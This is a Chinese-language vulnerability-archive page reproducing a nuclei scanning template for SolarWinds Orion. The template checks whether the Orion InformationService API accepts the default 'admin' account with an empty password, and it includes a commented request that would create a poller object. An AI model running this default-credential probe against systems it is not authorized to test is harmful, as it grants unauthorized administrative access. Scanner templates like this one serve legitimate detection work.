---
title: 'solarwinds-default-admin: SolarWinds Orion Default Login'
cve: ''
severity: 高危
type: ''
vendor: solarwinds
product: SolarWinds Orion
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/solarwinds/solarwinds-default-login.yaml
biupoc_url: https://poc.biu.life/ti/WkPLyhZ2pdneY-ARq0Q9YECCrqshhwtYxlRDpa9dARW4P0h9OWcb_kMhrPaK7UNfu7OSBifzd9YGYA44OkHhlaupgCD7UwI
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/solarwinds/solarwinds-default-login.yaml
- https://thwack.solarwinds.com/discussion/57041/retrieve-orion-web-console-login-credentials
- https://thwack.solarwinds.com/discussion/82611/default-install-username-and-password
- https://documentation.solarwinds.com/en/success_center/srm/content/srm-log-into-the-web-console.htm
- https://documentation.solarwinds.com/en/success_center/orionplatform/content/core-managing-web-accounts-sw1724.htm
- https://documentation.solarwinds.com/en/success_center/orionplatform/content/core-logging-in-to-the-web-console.htm
- https://www.atredis.com/blog/2018/10/24/fun-with-the-solarwinds-orion-platform
- https://solarwinds.github.io/OrionSDK/schema/Orion.Credential.html
- https://documentation.solarwinds.com/en/success_center/orionplatform/content/core-changing-an-account-password-sw1187.htm
---

# solarwinds-default-admin: SolarWinds Orion Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WkPLyhZ2pdneY-ARq0Q9YECCrqshhwtYxlRDpa9dARW4P0h9OWcb_kMhrPaK7UNfu7OSBifzd9YGYA44OkHhlaupgCD7UwI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SolarWinds Orion
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SolarWinds Orion default admin credentials were discovered.

## PoC

```yaml
id: solarwinds-default-admin

info:
  name: SolarWinds Orion Default Login
  author: dwisiswant0
  severity: high
  description: SolarWinds Orion default admin credentials were discovered.
  reference:
    - https://github.com/solarwinds/OrionSDK/wiki/REST
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: solarwinds,default-login,vuln

# Optional:
# POST /SolarWinds/InformationService/v3/Json/Create/Orion.Pollers HTTP/1.1
# {"PollerType":"Hello, world! from nuclei :-P", "NetObject":"N:1337", "NetObjectType":"N", "NetObjectID":1337}
http:
  - raw:
      - |
        GET /SolarWinds/InformationService/v3/Json/Query?query=SELECT+Uri+FROM+Orion.Pollers+ORDER+BY+PollerID+WITH+ROWS+1+TO+3+WITH+TOTALROWS HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username)}}
      - |
        GET /InformationService/v3/Json/Query?query=SELECT+Uri+FROM+Orion.Pollers+ORDER+BY+PollerID+WITH+ROWS+1+TO+3+WITH+TOTALROWS HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username)}}

    payloads:
      username:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Content-Type: application/json"
        part: header

      - type: regex
        regex:
          - "(totalRow|result|swi)s(:\\/\\/)?"
          - "(Orion\\.|Poller(ID)?)s?"
        condition: and
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f092a4194b0a2296458abd76e4abddae3548cc4cce305544a94df9421edaa3f9022100efb221829be45ef717299d3033bf7d751d778608b9d726c1d2274273a589c6e3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_solarwinds-default-admin-solarwinds-orion-default-login.yaml`](../../pocs/2025/2025_solarwinds-default-admin-solarwinds-orion-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/solarwinds/solarwinds-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/solarwinds/solarwinds-default-login.yaml
- https://thwack.solarwinds.com/discussion/57041/retrieve-orion-web-console-login-credentials
- https://thwack.solarwinds.com/discussion/82611/default-install-username-and-password
- https://documentation.solarwinds.com/en/success_center/srm/content/srm-log-into-the-web-console.htm
- https://documentation.solarwinds.com/en/success_center/orionplatform/content/core-managing-web-accounts-sw1724.htm
- https://documentation.solarwinds.com/en/success_center/orionplatform/content/core-logging-in-to-the-web-console.htm
- https://www.atredis.com/blog/2018/10/24/fun-with-the-solarwinds-orion-platform
- https://solarwinds.github.io/OrionSDK/schema/Orion.Credential.html
- https://documentation.solarwinds.com/en/success_center/orionplatform/content/core-changing-an-account-password-sw1187.htm
